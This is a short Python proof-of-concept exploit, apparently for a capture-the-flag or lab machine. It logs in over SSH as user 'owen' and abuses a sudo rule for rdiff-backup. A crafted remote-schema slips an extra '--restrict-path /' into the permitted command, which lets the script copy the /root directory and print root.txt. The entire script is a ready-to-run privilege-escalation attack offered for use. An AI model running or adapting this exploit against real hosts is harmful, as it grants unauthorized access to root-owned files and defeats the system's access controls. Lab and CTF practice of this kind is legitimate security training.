#!/usr/bin/env python3
"""Authorized-lab PoC: read /root/root.txt via rdiffbackup sudo wildcard as owen."""
import argparse
import paramiko

PW = "<redacted>"
SCHEMA = ("sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup "
          "--restrict-mode read-only --restrict-path / --tempdir /tmp/{h}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("target")
    args = ap.parse_args()

    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(args.target, username="owen", password=PW, timeout=15,
              look_for_keys=False, allow_agent=False)
    for cmd in [
        "mkdir -p /tmp/localhost",
        f"rdiff-backup --remote-schema '{SCHEMA}' 'localhost::/root' /tmp/root-copy",
        "cat /tmp/root-copy/root.txt",
    ]:
        _, out, err = c.exec_command(cmd, timeout=150)
        text = out.read().decode(errors="replace").strip()
        if text:
            print(text)
        e = err.read().decode(errors="replace").strip()
        if e:
            print("[stderr]", e[:400])
    c.close()


if __name__ == "__main__":
    main()
